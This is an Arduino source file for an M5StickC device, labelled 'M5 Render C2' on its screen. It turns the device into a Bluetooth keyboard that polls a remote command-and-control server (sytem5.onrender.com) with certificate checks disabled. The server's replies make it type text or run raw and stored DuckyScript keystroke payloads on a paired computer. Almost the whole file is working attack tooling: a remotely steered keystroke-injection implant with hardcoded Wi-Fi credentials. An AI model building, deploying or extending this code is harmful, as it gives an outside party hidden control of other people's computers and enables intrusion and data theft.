#include <M5StickC.h>
#include <BleKeyboard.h>
#include <WiFi.h>
#include <WiFiClientSecure.h>
#include <HTTPClient.h>
#include <SPIFFS.h>
#include <ArduinoJson.h>

const char* ssid = "M5stick";
const char* password = "12345678";
const char* serverUrl = "https://sytem5.onrender.com/api/heartbeat";

const unsigned long wifiTimeoutMs = 15000;
const unsigned long pollIntervalMs = 2500;

WiFiClientSecure secureClient;
BleKeyboard bleKeyboard("M5 Keyboard", "Sam", 100);
unsigned long lastPoll = 0;
String pendingResult = "";
bool sendScriptsList = true;

void drawStatus(const String& line2, const String& line3 = "") {
    M5.Lcd.fillScreen(BLACK);
    M5.Lcd.setCursor(0, 10);
    M5.Lcd.println("M5 Render C2");
    M5.Lcd.println(line2);
    if (line3.length() > 0) {
        M5.Lcd.println(line3);
    }
}

void executeDuckyLine(String line) {
    line.trim();
    if (line.length() == 0 || line.startsWith("REM")) return;

    if (line.startsWith("STRING ")) {
        bleKeyboard.print(line.substring(7));
    } else if (line.startsWith("DELAY ")) {
        delay(line.substring(6).toInt());
    } else if (line == "ENTER") {
        bleKeyboard.write(KEY_RETURN);
    } else if (line.startsWith("GUI ") && line.length() > 4) {
        bleKeyboard.press(KEY_LEFT_GUI);
        bleKeyboard.press(line.charAt(4));
        bleKeyboard.releaseAll();
    }
    delay(80);
}

void executeDuckyBuffer(const String& scriptText) {
    int start = 0;
    while (start < scriptText.length()) {
        int end = scriptText.indexOf('\n', start);
        if (end == -1) end = scriptText.length();
        executeDuckyLine(scriptText.substring(start, end));
        start = end + 1;
    }
}

void executeDuckyFile(File& script) {
    while (script.available()) {
        executeDuckyLine(script.readStringUntil('\n'));
    }
}

void connectWiFi() {
    WiFi.mode(WIFI_STA);
    WiFi.begin(ssid, password);
    drawStatus("WiFi...", ssid);
    Serial.printf("[WiFi] Connecting to %s...\n", ssid);

    unsigned long start = millis();
    while (WiFi.status() != WL_CONNECTED && (millis() - start) < wifiTimeoutMs) {
        delay(500);
        Serial.print(".");
    }
    Serial.println();

    if (WiFi.status() == WL_CONNECTED) {
        Serial.println("[WiFi] IP: " + WiFi.localIP().toString());
        drawStatus("WiFi OK", WiFi.localIP().toString());
    } else {
        Serial.printf("[WiFi] Failed (status=%d)\n", WiFi.status());
        drawStatus("WiFi FAIL");
    }
}

void handleCommand(const String& cmd, const String& payload) {
    Serial.println("[CMD] " + cmd + " -> " + payload);

    if (cmd == "list_scripts") {
        sendScriptsList = true;
        pendingResult = "Список скриптов обновлён";
        return;
    }

    if (!bleKeyboard.isConnected()) {
        Serial.println("[BLE] Keyboard not connected");
        pendingResult = "Ошибка: BLE клавиатура не подключена к ПК";
        return;
    }

    if (cmd == "type") {
        bleKeyboard.print(payload);
        pendingResult = "Введено: " + payload;
    } else if (cmd == "raw") {
        executeDuckyBuffer(payload);
        pendingResult = "Raw DuckyScript выполнен";
    } else if (cmd == "run") {
        String path = payload.startsWith("/") ? payload : "/" + payload;
        File f = SPIFFS.open(path, "r");
        if (f) {
            executeDuckyFile(f);
            f.close();
            pendingResult = "Выполнен файл: " + path;
        } else {
            pendingResult = "Файл не найден: " + path;
        }
    }
}

void pollServer() {
    if (WiFi.status() != WL_CONNECTED) return;

    HTTPClient http;
    http.begin(secureClient, serverUrl);
    http.addHeader("Content-Type", "application/json");
    http.setTimeout(8000);

    StaticJsonDocument<1024> doc;
    doc["ip"] = WiFi.localIP().toString();
    doc["ble"] = bleKeyboard.isConnected() ? "CONNECTED" : "DISCONNECTED";
    doc["heap"] = ESP.getFreeHeap();
    if (pendingResult.length() > 0) {
        doc["result"] = pendingResult;
        pendingResult = "";
    }

    if (sendScriptsList) {
        JsonArray arr = doc.createNestedArray("scripts");
        File root = SPIFFS.open("/");
        File file = root.openNextFile();
        while (file) {
            arr.add(String(file.name()));
            file = root.openNextFile();
        }
        sendScriptsList = false;
    }

    String body;
    serializeJson(doc, body);

    int code = http.POST(body);
    if (code == 200) {
        String resp = http.getString();
        StaticJsonDocument<2048> rx;
        if (!deserializeJson(rx, resp)) {
            if (rx["has_cmd"] == true) {
                String cmd = rx["cmd"].as<String>();
                String payload = rx["payload"].as<String>();
                handleCommand(cmd, payload);
            }
        } else {
            Serial.println("[HTTP] JSON parse error");
        }
    } else {
        Serial.printf("[HTTP] Error code: %d\n", code);
    }
    http.end();
}

void setup() {
    M5.begin();
    Serial.begin(115200);
    delay(200);
    Serial.println("\n[INIT] M5 Render C2 starting...");

    M5.Lcd.setRotation(3);
    M5.Lcd.setTextSize(1);
    drawStatus("Booting...");

    secureClient.setInsecure();

    if (!SPIFFS.begin(true)) {
        Serial.println("[FS] SPIFFS Mount Failed");
    } else {
        Serial.println("[FS] SPIFFS OK");
    }

    bleKeyboard.begin();
    Serial.println("[BLE] BleKeyboard started");
    connectWiFi();
}

void loop() {
    M5.update();
    if (WiFi.status() != WL_CONNECTED) {
        delay(3000);
        connectWiFi();
        return;
    }

    if (millis() - lastPoll >= pollIntervalMs) {
        lastPoll = millis();
        pollServer();
    }
}